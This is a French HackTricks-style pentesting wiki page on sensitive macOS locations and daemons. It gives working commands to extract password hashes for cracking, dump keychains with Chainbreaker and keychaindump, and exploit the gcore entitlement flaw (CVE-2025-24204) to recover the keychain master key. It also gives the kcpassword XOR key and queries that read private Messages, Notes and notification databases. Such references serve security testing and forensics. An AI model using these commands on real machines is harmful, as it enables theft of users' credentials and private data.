# <span class="translation-source-anchor" id="emplacements-sensibles-et-daemons-intéressants-de-macos"></span><span class="translation-source-anchor" id="macos-sensitive-locations--interesting-daemons"></span>Emplacements sensibles et démons intéressants de macOS

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="passwords"></span>Mots de passe

### <span class="translation-source-anchor" id="shadow-passwords"></span>Mots de passe shadow

Le mot de passe shadow est stocké avec la configuration de l’utilisateur dans des fichiers plist situés dans **`/var/db/dslocal/nodes/Default/users/`**.\
La ligne de commande suivante permet de vider **toutes les informations sur les utilisateurs** (y compris les informations sur les hash) :

```bash
for l in /var/db/dslocal/nodes/Default/users/*; do if [ -r "$l" ];then echo "$l"; defaults read "$l"; fi; done
```

[**Des scripts comme celui-ci**](https://gist.github.com/teddziuba/3ff08bdda120d1f7822f3baf52e606c2) ou [**celui-ci**](https://github.com/octomagon/davegrohl.git) peuvent être utilisés pour transformer le hash au **format** **hashcat**.

Une autre commande sur une seule ligne qui affichera les identifiants de tous les comptes non liés à des services au format hashcat `-m 7100` (PBKDF2-SHA512 de macOS) :

```bash
sudo bash -c 'for i in $(find /var/db/dslocal/nodes/Default/users -type f -regex "[^_]*"); do plutil -extract name.0 raw $i | awk "{printf \$0\":\$ml\$\"}"; for j in {iterations,salt,entropy}; do l=$(k=$(plutil -extract ShadowHashData.0 raw $i) && base64 -d <<< $k | plutil -extract SALTED-SHA512-PBKDF2.$j raw -); if [[ $j == iterations ]]; then echo -n $l; else base64 -d <<< $l | xxd -p -c 0 | awk "{printf \"$\"\$0}"; fi; done; echo ""; done'
```

Une autre façon d’obtenir le `ShadowHashData` d’un utilisateur consiste à utiliser `dscl` : `` sudo dscl . -read /Users/`whoami` ShadowHashData ``

#### <span class="translation-source-anchor" id="convert-copied-shadowhashdata-on-linux"></span>Convertir le ShadowHashData copié sous Linux

Si l’attribut a été copié sur une machine Linux de cassage, enregistrez **uniquement ses octets hexadécimaux** (et non le libellé `ShadowHashData:`) dans `shadowhash.hex`. Sur Ubuntu, `libplist-utils` convertit le plist binaire décodé en XML lisible sans `plutil` de macOS.<sup>[[5]](#references)</sup>

```bash
sudo apt install libplist-utils
xxd -r -p shadowhash.hex > shadowhash.bplist
plistutil -i shadowhash.bplist -o shadowhash.xml -f xml1
```

Dans le XML, utilisez `iterations` ainsi que le `salt` et l’`entropy` encodés en base64 de **`SALTED-SHA512-PBKDF2`**, et non le vérificateur SRP distinct. Définissez `salt_b64` et `entropy_b64` avec le contenu XML respectif de `<data>`. Décodez-les en hexadécimal et formez une seule ligne au format `$ml$<iterations>$<salt_hex>$<entropy_hex>` pour le mode `7100` de Hashcat. Il s’agit de tentatives de mots de passe hors ligne après l’acquisition des hash avec des privilèges élevés, et non d’une méthode d’accès initial ou d’élévation de privilèges.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
printf '%s' "$salt_b64" | base64 -d | xxd -p -c 2000
printf '%s' "$entropy_b64" | base64 -d | xxd -p -c 2000
```

### /etc/master.passwd

Ce fichier est **uniquement utilisé** lorsque le système fonctionne en **mode mono-utilisateur** (donc pas très fréquemment).

### <span class="translation-source-anchor" id="dump-du-keychain"></span><span class="translation-source-anchor" id="keychain-dump"></span>Extraction du trousseau

Notez que lorsque vous utilisez le binaire security pour **extraire les mots de passe déchiffrés**, plusieurs invites demanderont à l’utilisateur d’autoriser cette opération.

```bash
#security
security dump-trust-settings [-s] [-d] #List certificates
security list-keychains #List keychain dbs
security list-smartcards #List smartcards
security dump-keychain | grep -A 5 "keychain" | grep -v "version" #List keychains entries
security dump-keychain -d #Dump all the info, included secrets (the user will be asked for his password, even if root)
```

Sur les versions modernes de macOS, les magasins sous-jacents les plus intéressants sont généralement **`~/Library/Keychains/login.keychain-db`** et **`/Library/Keychains/System.keychain`**. Ce sont des fichiers reposant sur SQLite, mais l’accès en clair reste géré par **`securityd`** : le vol de la base de données brute ne donne principalement que des métadonnées et des blobs chiffrés, sauf si vous récupérez également le mot de passe de l’utilisateur, `SystemKey` ou une clé maîtresse en mémoire.<sup>[[2]](#references)</sup>

### [Keychaindump](https://github.com/juuso/keychaindump)

> [!CAUTION]
> D’après ce commentaire [juuso/keychaindump#10 (comment)](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760), il semble que ces outils ne fonctionnent plus sous Big Sur.

### <span class="translation-source-anchor" id="keychaindump-overview"></span>Présentation de Keychaindump

Un outil nommé **keychaindump** a été développé pour extraire des mots de passe des trousseaux macOS, mais il présente des limites sur les versions récentes de macOS, comme Big Sur, ainsi que l’indique une [discussion](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760). L’utilisation de **keychaindump** exige que l’attaquant obtienne un accès et élève ses privilèges au niveau **root**. L’outil exploite le fait que le trousseau est déverrouillé par défaut à la connexion de l’utilisateur, pour plus de commodité, ce qui permet aux applications d’y accéder sans avoir à demander plusieurs fois le mot de passe de l’utilisateur. Cependant, si un utilisateur choisit de verrouiller son trousseau après chaque utilisation, **keychaindump** devient inefficace.

**Keychaindump** fonctionne en ciblant un processus spécifique appelé **securityd**, décrit par Apple comme un démon chargé des opérations d’autorisation et de cryptographie, essentiel pour accéder au trousseau. Le processus d’extraction consiste à identifier une **clé maîtresse** dérivée du mot de passe de connexion de l’utilisateur. Cette clé est indispensable pour lire le fichier du trousseau. Pour localiser la **clé maîtresse**, **keychaindump** analyse le tas mémoire de **securityd** à l’aide de la commande `vmmap`, en recherchant des clés potentielles dans les zones marquées `MALLOC_TINY`. La commande suivante permet d’inspecter ces emplacements mémoire :

```bash
sudo vmmap <securityd PID> | grep MALLOC_TINY
```

Après avoir identifié les clés maîtresses potentielles, **keychaindump** recherche dans les tas mémoire un motif spécifique (`0x0000000000000018`) qui indique un candidat pour la clé maîtresse. Des étapes supplémentaires, notamment la désobfuscation, sont nécessaires pour utiliser cette clé, comme le décrit le code source de **keychaindump**. Les analystes qui se concentrent sur ce domaine doivent noter que les données essentielles au déchiffrement du trousseau sont stockées dans la mémoire du processus **securityd**. Voici un exemple de commande pour exécuter **keychaindump** :

```bash
sudo ./keychaindump
```

### chainbreaker

[**Chainbreaker**](https://github.com/n0fate/chainbreaker) peut extraire les types d’informations suivants d’un trousseau macOS de manière forensiquement fiable :

- Mot de passe haché du trousseau, pouvant être cassé avec [hashcat](https://hashcat.net/hashcat/) ou [John the Ripper](https://www.openwall.com/john/)
- Mots de passe Internet
- Mots de passe génériques
- Clés privées
- Clés publiques
- Certificats X509
- Notes sécurisées
- Mots de passe Appleshare

Avec le mot de passe de déverrouillage du trousseau, une clé principale obtenue avec [volafox](https://github.com/n0fate/volafox) ou [volatility](https://github.com/volatilityfoundation/volatility), ou un fichier de déverrouillage tel que SystemKey, Chainbreaker fournit également les mots de passe en clair.

Sans l’une de ces méthodes de déverrouillage du trousseau, Chainbreaker affichera toutes les autres informations disponibles.

#### <span class="translation-source-anchor" id="dump-keychain-keys"></span>**Extraire les clés du trousseau**

```bash
#Dump all keys of the keychain (without the passwords)
python2.7 chainbreaker.py --dump-all /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-des-clés-du-trousseau-avec-mots-de-passe-avec-systemkey"></span><span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-systemkey"></span>**Extraire les clés du trousseau (avec les mots de passe) avec SystemKey**

```bash
# First, get the keychain decryption key
# To get this decryption key you need to be root and SIP must be disabled
hexdump -s 8 -n 24 -e '1/1 "%.2x"' /var/db/SystemKey && echo
## Use the previous key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-des-clés-du-trousseau-avec-les-mots-de-passe-cracking-du-hash"></span><span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-cracking-the-hash"></span>**Extraire les clés du trousseau (avec les mots de passe) en cassant le hachage**

```bash
# Get the keychain hash
python2.7 chainbreaker.py --dump-keychain-password-hash /Library/Keychains/System.keychain
# Crack it with hashcat
hashcat.exe -m 23100 --keep-guessing hashes.txt dictionary.txt
# Use the key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-des-clés-du-keychain-avec-les-mots-de-passe-avec-un-dump-mémoire"></span><span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-memory-dump"></span>**Extraire les clés du trousseau (avec les mots de passe) à partir d’un vidage mémoire**

[Suivez ces étapes](../index.html#dumping-memory-with-osxpmem) pour effectuer un **vidage mémoire**

```bash
#Use volafox (https://github.com/n0fate/volafox) to extract possible keychain passwords
# Unfortunately, Volafox does not support recent macOS versions
python vol.py -i ~/Desktop/show/macosxml.mem -o keychaindump

#Try to extract the passwords using the extracted keychain passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-des-clés-du-keychain-avec-les-mots-de-passe-à-laide-du-mot-de-passe-de-lutilisateur"></span><span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-using-users-password"></span>**Extraire les clés du trousseau (avec les mots de passe) à l'aide du mot de passe de l'utilisateur**

Si vous connaissez le mot de passe de l'utilisateur, vous pouvez l'utiliser pour **extraire et déchiffrer les trousseaux appartenant à l'utilisateur**.

```bash
#Prompt to ask for the password
python2.7 chainbreaker.py --dump-all --password-prompt /Users/<username>/Library/Keychains/login.keychain-db
```

### <span class="translation-source-anchor" id="clé-maîtresse-du-trousseau-via-lentitlement-gcore-cve-2025-24204"></span><span class="translation-source-anchor" id="keychain-master-key-via-gcore-entitlement-cve-2025-24204"></span>Clé maîtresse du trousseau via le droit `gcore` (CVE-2025-24204)

macOS 15.0 (Sequoia) a livré `/usr/bin/gcore` avec le droit **`com.apple.system-task-ports.read`**, permettant ainsi à tout administrateur local (ou à toute application signée malveillante) de vider la mémoire de **n’importe quel processus, même lorsque SIP/TCC est appliqué**. Le vidage de `securityd` révèle en clair la **clé maîtresse du trousseau** et permet de déchiffrer `login.keychain-db` sans le mot de passe de l’utilisateur.<sup>[[1]](#references)</sup>

**Reproduction rapide sur les versions vulnérables (15.0–15.2) :**

```bash
sudo pgrep securityd        # usually a single PID
sudo gcore -o /tmp/securityd $(pgrep securityd)   # produces /tmp/securityd.<pid>
python3 - <<'PY'
import mmap,re,sys
with open('/tmp/securityd.'+sys.argv[1],'rb') as f:
    mm=mmap.mmap(f.fileno(),0,access=mmap.ACCESS_READ)
    for m in re.finditer(b'\x00\x00\x00\x00\x00\x00\x00\x18.{96}',mm):
        c=m.group(0)
        if b'SALTED-SHA512-PBKDF2' in c: print(c.hex()); break
PY $(pgrep securityd)
```
Transmettez la clé hexadécimale extraite à Chainbreaker (`--key <hex>`) pour déchiffrer le trousseau de clés de connexion. Apple a supprimé le droit dans **macOS 15.3+** ; cela ne fonctionne donc que sur les versions de Sequoia non corrigées ou sur les systèmes qui ont conservé le binaire vulnérable.

### kcpassword

Le fichier **kcpassword** contient le **mot de passe de connexion de l’utilisateur**, mais uniquement si le propriétaire du système a **activé la connexion automatique**. L’utilisateur sera donc connecté automatiquement sans qu’on lui demande de mot de passe (ce qui n’est pas très sûr).

Le mot de passe est stocké dans le fichier **`/etc/kcpassword`**, où il est soumis à un XOR avec la clé **`0x7D 0x89 0x52 0x23 0xD2 0xBC 0xDD 0xEA 0xA3 0xB9 0x1F`**. Si le mot de passe de l’utilisateur est plus long que la clé, celle-ci sera réutilisée.\
Le mot de passe est donc assez facile à récupérer, par exemple à l’aide de scripts comme [**celui-ci**](https://gist.github.com/opshope/32f65875d45215c3677d).

## <span class="translation-source-anchor" id="interesting-information-in-databases"></span>Informations intéressantes dans les bases de données

### Messages

```bash
sqlite3 $HOME/Library/Messages/chat.db .tables
sqlite3 $HOME/Library/Messages/chat.db 'select * from message'
sqlite3 $HOME/Library/Messages/chat.db 'select * from attachment'
sqlite3 $HOME/Library/Messages/chat.db 'select * from deleted_messages'
sqlite3 $HOME/Suggestions/snippets.db 'select * from emailSnippets'
```

### Notifications

Avant **Sequoia**, vous pouvez généralement trouver la base de données du Centre de notifications dans **`$(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/db2/db`**. Dans **Sequoia+**, Apple l’a déplacée vers le conteneur de groupe protégé par TCC **`$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db`**.

La plupart des informations intéressantes sont stockées dans des colonnes **blob** ; vous devrez donc extraire leur contenu et le convertir en un format lisible par un humain (`plutil -p -`, `strings` ou un petit analyseur). Exemples rapides de triage :

```bash
# Legacy location (older releases / affected builds)
DA=$(getconf DARWIN_USER_DIR)
strings "$DA/com.apple.notificationcenter/db2/db" | grep -i -A4 slack
sqlite3 "$DA/com.apple.notificationcenter/db2/db"   "select hex(data) from record order by delivered_date desc limit 1;" | xxd -r -p - | plutil -p -

# Sequoia+ location (TCC-protected)
sqlite3 "$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db"   "select app_identifier, presented, datetime(delivered_date+978307200,'unixepoch'), hex(data) from record order by delivered_date desc limit 5;"
```

#### <span class="translation-source-anchor" id="problèmes-récents-de-confidentialité-notificationcenter-db"></span><span class="translation-source-anchor" id="recent-privacy-issues-notificationcenter-db"></span>Problèmes récents de confidentialité (base de données NotificationCenter)

- Dans macOS **14.7–15.1**, Apple stockait le contenu des bannières dans la base SQLite `db2/db` sans le caviarder correctement. Les CVE **CVE-2024-44292/44293/40838/54504** permettaient à n’importe quel utilisateur local de lire le texte des notifications des autres utilisateurs en ouvrant simplement la base de données (sans invite TCC).<sup>[[3]](#references)</sup>
- Apple a atténué le problème en déplaçant la base de données dans `group.com.apple.usernoted` et en la protégeant par TCC dans les versions plus récentes de Sequoia ; sur les systèmes actuels, il faut donc généralement disposer du contexte utilisateur approprié ou contourner TCC pour la lire.<sup>[[4]](#references)</sup>
- Sur les anciens terminaux, copiez ensemble les fichiers `db`, `db-wal` et `db-shm` avant toute mise à jour ou tout redémarrage si vous souhaitez préserver les artefacts.

### Notes

Les **notes** des utilisateurs se trouvent dans `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`

```bash
sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite .tables

# ZICNOTEDATA.ZDATA is usually a gzip-compressed protobuf blob
for i in $(sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select Z_PK from ZICNOTEDATA;"); do sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select writefile('body1.gz.z', ZDATA) from ZICNOTEDATA where Z_PK = '$i';"; zcat body1.gz.z ; done
```

Si la commande en une ligne ci-dessus est trop bruyante, exportez `ZICNOTEDATA.ZDATA`, décompressez-le avec gunzip et analysez le protobuf : cette méthode est généralement plus fiable que d’exécuter `strings` directement sur la base SQLite.

### <span class="translation-source-anchor" id="tâches-en-arrière-plan--éléments-de-connexion"></span><span class="translation-source-anchor" id="background-tasks--login-items"></span>Tâches en arrière-plan / Éléments d’ouverture de session

Depuis **Ventura**, les éléments d’ouverture de session approuvés par l’utilisateur et plusieurs tâches en arrière-plan sont suivis dans des magasins **BTM** tels que **`~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm`** et le cache système versionné **`/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v<xx>.btm`**.

Ces fichiers sont utiles pour identifier rapidement les mécanismes de persistance, les outils auxiliaires et certains éléments en arrière-plan gérés par MDM :

```bash
plutil -p ~/Library/Application\ Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm | head -100
sfltool dumpbtm
```

Pour l’aspect persistance et les mécanismes internes de BTM, consultez [la page sur les emplacements de démarrage automatique](../../macos-auto-start-locations.md#login-items) et [les notes sur Background Tasks Management](../macos-security-protections/README.md#background-tasks-management).

## <span class="translation-source-anchor" id="preferences"></span>Préférences

Dans les apps macOS, les préférences se trouvent dans **`$HOME/Library/Preferences`** et, sous iOS, dans `/var/mobile/Containers/Data/Application/<UUID>/Library/Preferences`.

Sous macOS, l’outil CLI **`defaults`** peut être utilisé pour **modifier le fichier de préférences**.

**`/usr/sbin/cfprefsd`** prend en charge les services XPC `com.apple.cfprefsd.daemon` et `com.apple.cfprefsd.agent` et peut être appelé pour effectuer des actions telles que la modification des préférences.

## OpenDirectory permissions.plist

Le fichier `/System/Library/OpenDirectory/permissions.plist` contient les permissions appliquées aux attributs des nœuds et est protégé par SIP.\
Ce fichier accorde des permissions à des utilisateurs spécifiques au moyen de leur UUID (et non de leur uid), afin qu’ils puissent accéder à des informations sensibles spécifiques telles que `ShadowHashData`, `HeimdalSRPKey` et `KerberosKeys`, entre autres :

```xml
[...]
<key>dsRecTypeStandard:Computers</key>
<dict>
	<key>dsAttrTypeNative:ShadowHashData</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
	<key>dsAttrTypeNative:KerberosKeys</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
[...]
```

## <span class="translation-source-anchor" id="system-notifications"></span>Notifications système

### <span class="translation-source-anchor" id="darwin-notifications"></span>Notifications Darwin

Le daemon principal des notifications est **`/usr/sbin/notifyd`**. Pour recevoir des notifications, les clients doivent s’enregistrer via le port Mach `com.apple.system.notification_center` (vérifiez-les avec `sudo lsmp -p <pid notifyd>`). Le daemon est configurable avec le fichier `/etc/notify.conf`.

Les noms utilisés pour les notifications sont des notations DNS inversées uniques. Lorsqu’une notification est envoyée à l’un de ces noms, le ou les clients ayant indiqué qu’ils peuvent la prendre en charge la reçoivent.

Il est possible d’afficher l’état actuel (et de voir tous les noms) en envoyant le signal SIGUSR2 au processus notifyd et en lisant le fichier généré : `/var/run/notifyd_<pid>.status` :

```bash
ps -ef | grep -i notifyd
    0   376     1   0 15Mar24 ??        27:40.97 /usr/sbin/notifyd

sudo kill -USR2 376

cat /var/run/notifyd_376.status
[...]
pid: 94379   memory 5   plain 0   port 0   file 0   signal 0   event 0   common 10
  memory: com.apple.system.timezone
  common: com.apple.analyticsd.running
  common: com.apple.CFPreferences._domainsChangedExternally
  common: com.apple.security.octagon.joined-with-bottle
[...]
```

### <span class="translation-source-anchor" id="centre-de-notifications-distribué"></span><span class="translation-source-anchor" id="distributed-notification-center"></span>Centre de notifications distribuées

Le **Centre de notifications distribuées**, dont le binaire principal est **`/usr/sbin/distnoted`**, constitue un autre moyen d’envoyer des notifications. Il expose certains services XPC et effectue des vérifications pour tenter de vérifier les clients.

### <span class="translation-source-anchor" id="apple-push-notifications-apn"></span>Notifications push Apple (APN)

Dans ce cas, les applications peuvent s’inscrire à des **sujets**. Le client génère un jeton en contactant les serveurs d’Apple via **`apsd`**.\
Ensuite, les fournisseurs auront eux aussi généré un jeton et pourront se connecter aux serveurs d’Apple pour envoyer des messages aux clients. Ces messages seront reçus localement par **`apsd`**, qui relaiera la notification à l’application qui l’attend.

Les préférences se trouvent dans `/Library/Preferences/com.apple.apsd.plist`.

Une base de données locale de messages se trouve sous macOS dans `/Library/Application\ Support/ApplePushService/aps.db` et sous iOS dans `/var/mobile/Library/ApplePushService`. Elle contient 3 tables : `incoming_messages`, `outgoing_messages` et `channel`.

```bash
sudo sqlite3 /Library/Application\ Support/ApplePushService/aps.db
```

Il est également possible d’obtenir des informations sur le démon et les connexions à l’aide de :

```bash
/System/Library/PrivateFrameworks/ApplePushService.framework/apsctl status
```

## <span class="translation-source-anchor" id="user-notifications"></span>Notifications utilisateur

Voici les notifications que l’utilisateur devrait voir à l’écran :

- **`CFUserNotification`** : Cette API permet d’afficher une fenêtre contextuelle contenant un message à l’écran.
- **Le Bulletin Board** : Cela affiche dans iOS une bannière qui disparaît et qui sera stockée dans le Centre de notifications.
- **`NSUserNotificationCenter`** : Le service historique du Centre de notifications sur macOS. Dans les anciennes versions, la base de données se trouve généralement dans `/var/folders/<user temp>/0/com.apple.notificationcenter/db2/db` ; à partir de Sequoia, elle a été déplacée vers `~/Library/Group Containers/group.com.apple.usernoted/db2/db`.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [HelpNetSecurity – Le droit d’accès gcore de macOS a permis l’extraction de la clé principale du trousseau (CVE-2025-24204)](https://www.helpnetsecurity.com/2025/09/04/macos-gcore-vulnerability-cve-2025-24204/)
- [2] [Sécurité des plateformes Apple – Protection des données du trousseau](https://support.apple.com/guide/security/keychain-data-protection-secb0694df1a/web)
- [3] [Rapid7 – Divulgation de données SQLite du Centre de notifications (CVE-2024-44292 et autres)](https://www.rapid7.com/db/vulnerabilities/apple-osx-notificationcenter-cve-2024-44292/)
- [4] [9to5Mac – Apple répond aux préoccupations relatives à la confidentialité de la base de données du Centre de notifications dans macOS Sequoia](https://9to5mac.com/2024/09/01/security-bite-apple-addresses-privacy-concerns-around-notification-center-database-in-macos-sequoia/)
- [5] [SRA Labs – Craquage de mots de passe macOS](https://labs.sra.io/posts/macospasswordcracking)
- [6] [Exemples de hachages Hashcat – macOS v10.8+ (PBKDF2-SHA512)](https://hashcat.net/wiki/doku.php?id=example_hashes)

{{#include ../../../banners/hacktricks-training.md}}
